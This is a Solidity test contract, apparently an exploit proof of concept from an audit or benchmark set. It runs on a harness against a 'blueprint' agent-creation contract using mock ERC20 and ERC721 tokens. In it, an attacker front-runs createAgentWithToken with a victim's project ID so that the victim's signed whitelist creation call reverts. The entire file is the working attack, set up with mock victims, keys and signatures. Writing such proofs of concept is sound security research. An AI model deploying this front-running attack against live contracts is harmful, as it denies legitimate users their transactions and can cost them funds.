// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_295_L11_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker;
    address victim1;
    address victim2;
    uint256 constant PK1 = 0xB0B1;
    uint256 constant PK2 = 0xB0B2;
    uint256 constant PK_ATTACKER = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        attacker = vm.addr(PK_ATTACKER);
        victim1 = vm.addr(PK1);
        victim2 = vm.addr(PK2);

        _attacker(attacker);
        _victim(victim2);
        _protocol(address(blueprint));

        _setup();

        bytes32 projectA = bytes32(uint256(1));
        bytes32 projectB = bytes32(uint256(2));
        string memory prop = "proposal";
        string memory url = "https://server";

        bytes memory dataBefore = _whitelistCallData(PK1, projectA, prop, url, 1);
        vm.prank(victim1);
        bool okBefore = _probe("whitelistAgentCreation", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.createAgentWithToken(projectB, prop, address(0), url, address(mockToken));

        bytes memory dataAfter = _whitelistCallData(PK2, projectB, prop, url, 2);
        vm.prank(victim2);
        bool okAfter = _probe("whitelistAgentCreation", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert");
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);

        address[] memory wl = new address[](2);
        wl[0] = victim1;
        wl[1] = victim2;
        blueprint.setWhitelistAddresses(wl);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _whitelistCallData(
        uint256 pk,
        bytes32 projectId,
        string memory prop,
        string memory url,
        uint256 tokenId
    ) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        return abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)")),
            projectId,
            prop,
            address(0),
            url,
            tokenId,
            sig
        );
    }
}
